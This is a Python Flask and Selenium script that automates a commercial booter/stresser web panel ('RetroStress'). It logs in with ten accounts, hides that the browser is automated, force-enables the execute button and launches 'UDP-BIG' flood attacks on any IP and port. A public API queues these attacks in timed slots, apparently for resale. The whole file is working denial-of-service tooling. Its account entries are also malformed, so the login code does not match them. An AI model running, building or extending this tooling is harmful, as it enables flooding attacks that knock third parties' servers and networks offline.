from flask import Flask, request, jsonify
from selenium import webdriver
from selenium.webdriver.chrome.service import Service
from selenium.webdriver.chrome.options import Options
from selenium.webdriver.common.by import By
from selenium.webdriver.support.ui import WebDriverWait
from selenium.webdriver.support import expected_conditions as EC
from selenium.webdriver.common.keys import Keys
from webdriver_manager.chrome import ChromeDriverManager
import time
import threading
import queue
import sys
from datetime import datetime

app = Flask(__name__)

# ============ CONFIGURATION ============
BASE_URL = "https://retrostress.net"

# 10 RetroStress Accounts (Add your 10 accounts here)
ACCOUNTS = [
    {"username": "account1", "5913fbaf604d4bb69ff178f3b23f34e2b21a58cccd7d4bd4ac15efdab8e7f654": "KEY_1"},
    {"username": "account2", "99f50555d85a450ea97a1b47d3c38cddee01b20298a546799329cb687475d3eb": "KEY_2"},
    {"username": "account3", "e444fe7bf68f4321ad2fddbe39b66dd9031f05a96e9e42bca46b6ca0cbbab322": "KEY_3"},
    {"username": "account4", "e8cc56eea74341ebbc8824e80f8a116e31023a9660594cea829cd67e2db5643e": "KEY_4"},
    {"username": "account5", "77ac43b99de64dd383ae598b4c3e48bc7ff29cef1d14409d96a96ba0fc08ec2d": "KEY_5"},
    {"username": "account6", "e793759eaa0a4301818990d88decfb1fabb323ba321b403188d3b02a7aa19c06": "KEY_6"},
    {"username": "account7", "2943c713ccd54601a6b7bdcddf14bc55548891642bb84bd89b5b367f553a6b5c": "KEY_7"},
    {"username": "account8", "96e18f76aedd432187ac1e6c7e2157fac44b74acfc8743dd8c64c1eb1cbbd78e": "KEY_8"},
    {"username": "account9", "46005d16f78b4a149163a654e0bfc4634b94c68940fb43cfb84730b7cab6c119": "KEY_9"},
    {"username": "account10", "2f8788691aa5448a888bb5205e3cd6ae8178e09b33c44a38a6352ddefca9b9e2": "KEY_10"},
]

# Slot configuration
SLOT_DURATION = 30  # seconds per slot
TOTAL_USER_TIME = 300  # 5 minutes per user
MAX_SLOTS = len(ACCOUNTS)  # 10 slots

# Attack queue
attack_queue = queue.Queue()
active_slots = {}
slot_lock = threading.Lock()

class RetroSlot:
    """Individual slot with RetroStress account"""
    
    def __init__(self, slot_id, account):
        self.slot_id = slot_id
        self.account = account
        self.driver = None
        self.wait = None
        self.is_occupied = False
        self.current_user = None
        self.user_time_left = 0
        self.is_running = False
        
    def setup_browser(self):
        """Setup Chrome browser for this slot"""
        chrome_options = Options()
        chrome_options.add_argument("--headless=new")
        chrome_options.add_argument("--no-sandbox")
        chrome_options.add_argument("--disable-dev-shm-usage")
        chrome_options.add_argument("--window-size=1920,1080")
        chrome_options.add_argument("--disable-blink-features=AutomationControlled")
        chrome_options.add_experimental_option("excludeSwitches", ["enable-automation"])
        
        driver = webdriver.Chrome(service=Service(ChromeDriverManager().install()), options=chrome_options)
        return driver
    
    def login(self):
        """Login to RetroStress"""
        try:
            self.driver = self.setup_browser()
            self.wait = WebDriverWait(self.driver, 30)
            
            self.driver.get(f"{BASE_URL}/auth")
            time.sleep(3)
            
            key_input = self.wait.until(EC.presence_of_element_located((By.ID, "accessKey")))
            key_input.send_keys(self.account["access_key"])
            time.sleep(1)
            
            login_btn = self.driver.find_element(By.ID, "loginSubmitBtn")
            login_btn.click()
            time.sleep(5)
            
            self.driver.get(f"{BASE_URL}/panel")
            time.sleep(3)
            
            print(f"[✓] Slot {self.slot_id}: {self.account['username']} logged in")
            return True
            
        except Exception as e:
            print(f"[✗] Slot {self.slot_id}: Login failed - {e}")
            return False
    
    def clear_field(self, element):
        """Clear input field completely"""
        element.click()
        element.send_keys(Keys.CONTROL + "a")
        element.send_keys(Keys.BACKSPACE)
        time.sleep(0.3)
    
    def launch_attack(self, target_ip, target_port, duration):
        """Launch attack from this slot"""
        try:
            # Refresh panel
            self.driver.get(f"{BASE_URL}/panel")
            time.sleep(3)
            
            # Remove overlays
            self.driver.execute_script("""
                var overlays = document.querySelectorAll('.mud-overlay');
                overlays.forEach(el => el.remove());
            """)
            time.sleep(1)
            
            # Fill IP
            ip_input = self.driver.find_element(By.CSS_SELECTOR, "input[placeholder='127.0.0.1']")
            self.clear_field(ip_input)
            ip_input.send_keys(target_ip)
            
            # Fill Port
            port_input = self.driver.find_element(By.CSS_SELECTOR, "input[type='number']")
            self.clear_field(port_input)
            port_input.send_keys(str(target_port))
            time.sleep(0.5)
            
            # Select UDP
            udp_btns = self.driver.find_elements(By.XPATH, "//button[contains(text(), 'UDP')]")
            for btn in udp_btns:
                if "UDP" in btn.text:
                    self.driver.execute_script("arguments[0].click();", btn)
                    break
            time.sleep(0.5)
            
            # Select method
            method_inputs = self.driver.find_elements(By.CSS_SELECTOR, ".method-autocomplete input")
            if method_inputs:
                self.clear_field(method_inputs[0])
                method_inputs[0].send_keys("UDP-BIG")
                time.sleep(0.5)
                method_inputs[0].send_keys(Keys.ENTER)
            time.sleep(0.5)
            
            # Set duration
            duration_inputs = self.driver.find_elements(By.CSS_SELECTOR, "input[type='number']")
            if len(duration_inputs) > 1:
                self.clear_field(duration_inputs[1])
                duration_inputs[1].send_keys(str(duration))
            time.sleep(1)
            
            # Click execute
            execute_btn = self.driver.find_element(By.CSS_SELECTOR, "button.panel-btn.accent")
            self.driver.execute_script("arguments[0].removeAttribute('disabled');", execute_btn)
            time.sleep(0.5)
            self.driver.execute_script("arguments[0].click();", execute_btn)
            
            print(f"[✓] Slot {self.slot_id}: Attack sent to {target_ip}:{target_port}")
            return True
            
        except Exception as e:
            print(f"[✗] Slot {self.slot_id}: Attack failed - {e}")
            return False
    
    def run_slot(self, target_ip, target_port, user_id, user_total_time):
        """Run this slot for a user"""
        self.is_occupied = True
        self.current_user = user_id
        remaining_time = user_total_time
        
        print(f"[→] Slot {self.slot_id}: User {user_id} started. Time left: {remaining_time}s")
        
        while remaining_time > 0 and self.is_occupied:
            attack_duration = min(SLOT_DURATION, remaining_time)
            
            # Launch attack
            success = self.launch_attack(target_ip, target_port, attack_duration)
            
            if success:
                print(f"[✓] Slot {self.slot_id}: User {user_id} attacked for {attack_duration}s")
                remaining_time -= attack_duration
                self.user_time_left = remaining_time
                
                if remaining_time > 0:
                    print(f"[→] Slot {self.slot_id}: User {user_id} continues. {remaining_time}s left")
                    time.sleep(2)  # Small gap between attacks
            else:
                print(f"[✗] Slot {self.slot_id}: Attack failed for User {user_id}")
                break
        
        print(f"[✓] Slot {self.slot_id}: User {user_id} completed! Total time: {user_total_time}s")
        self.is_occupied = False
        self.current_user = None
        self.user_time_left = 0

class SlotManager:
    """Manages all slots and user rotation"""
    
    def __init__(self, accounts):
        self.slots = []
        self.user_queue = []
        self.user_sessions = {}
        self.next_user_id = 1
        
        # Create slots for each account
        for i, account in enumerate(accounts):
            slot = RetroSlot(i + 1, account)
            if slot.login():
                self.slots.append(slot)
        
        print(f"\n[✓] Initialized {len(self.slots)} slots out of {len(accounts)} accounts")
    
    def add_user(self, target_ip, target_port, duration):
        """Add a new user to the rotation system"""
        user_id = self.next_user_id
        self.next_user_id += 1
        
        user_session = {
            "id": user_id,
            "ip": target_ip,
            "port": target_port,
            "total_time": duration,
            "time_left": duration,
            "status": "queued",
            "start_time": datetime.now().isoformat()
        }
        
        self.user_queue.append(user_session)
        self.user_sessions[user_id] = user_session
        
        print(f"\n[+] New User {user_id} added: {target_ip}:{target_port} for {duration}s")
        
        # Try to assign immediately to free slot
        self.assign_users_to_slots()
        
        return user_id
    
    def assign_users_to_slots(self):
        """Assign waiting users to free slots"""
        with slot_lock:
            for slot in self.slots:
                if not slot.is_occupied and self.user_queue:
                    user = self.user_queue.pop(0)
                    user["status"] = "running"
                    
                    # Start slot in new thread
                    thread = threading.Thread(
                        target=slot.run_slot,
                        args=(user["ip"], user["port"], user["id"], user["total_time"])
                    )
                    thread.daemon = True
                    thread.start()
                    
                    print(f"[→] Assigned User {user['id']} to Slot {slot.slot_id}")
    
    def get_status(self):
        """Get current system status"""
        active_users = []
        for slot in self.slots:
            if slot.is_occupied:
                active_users.append({
                    "slot": slot.slot_id,
                    "user": slot.current_user,
                    "time_left": slot.user_time_left
                })
        
        return {
            "total_slots": len(self.slots),
            "active_slots": sum(1 for s in self.slots if s.is_occupied),
            "free_slots": sum(1 for s in self.slots if not s.is_occupied),
            "users_in_queue": len(self.user_queue),
            "active_users": active_users,
            "total_users_served": self.next_user_id - 1
        }

# Initialize slot manager
print("[*] Starting Slot Manager with 10 accounts...")
slot_manager = None

@app.route('/api/attack', methods=['GET'])
def attack():
    """Add attack to rotation system"""
    ip = request.args.get('ip')
    port = request.args.get('port')
    duration = request.args.get('time')
    
    if not all([ip, port, duration]):
        return jsonify({"error": "Missing parameters"}), 400
    
    try:
        duration = int(duration)
        if duration > TOTAL_USER_TIME:
            return jsonify({
                "error": f"Max duration is {TOTAL_USER_TIME} seconds per user"
            }), 400
    except:
        return jsonify({"error": "Duration must be number"}), 400
    
    # Add user to rotation
    user_id = slot_manager.add_user(ip, port, duration)
    
    return jsonify({
        "status": "queued",
        "user_id": user_id,
        "message": f"User {user_id} added to rotation. Each slot gets {SLOT_DURATION}s",
        "total_time": duration,
        "slots_available": len(slot_manager.slots)
    })

@app.route('/api/status', methods=['GET'])
def status():
    """Get system status"""
    if slot_manager:
        return jsonify(slot_manager.get_status())
    return jsonify({"error": "System not ready"})

@app.route('/api/slots', methods=['GET'])
def slots_info():
    """Get slot information"""
    slots_info = []
    for slot in slot_manager.slots:
        slots_info.append({
            "slot_id": slot.slot_id,
            "username": slot.account["username"],
            "is_occupied": slot.is_occupied,
            "current_user": slot.current_user,
            "time_left": slot.user_time_left
        })
    return jsonify({"slots": slots_info})

@app.route('/health', methods=['GET'])
def health():
    return jsonify({
        "status": "healthy",
        "total_slots": len(slot_manager.slots) if slot_manager else 0,
        "slot_duration": SLOT_DURATION,
        "max_user_time": TOTAL_USER_TIME
    })

if __name__ == "__main__":
    print("="*60)
    print("USER SLOT ROTATION SYSTEM - 10 RETRO ACCOUNTS")
    print("="*60)
    print(f"Slot Duration: {SLOT_DURATION} seconds")
    print(f"Max User Time: {TOTAL_USER_TIME} seconds")
    print(f"Total Slots: {MAX_SLOTS}")
    print("="*60)
    
    # Initialize slot manager
    slot_manager = SlotManager(ACCOUNTS)
    
    if len(slot_manager.slots) == 0:
        print("[-] No slots initialized. Check your account keys.")
        sys.exit(1)
    
    print("\n[+] System Ready!")
    print("\n📡 API Endpoints:")
    print("   POST /api/attack?ip=X&port=Y&time=Z - Add attack")
    print("   GET  /api/status - Check system status")
    print("   GET  /api/slots - Check slot status")
    print("   GET  /health - Health check")
    print("\n" + "="*60)
    
    app.run(host='0.0.0.0', port=5001, debug=False, threaded=True)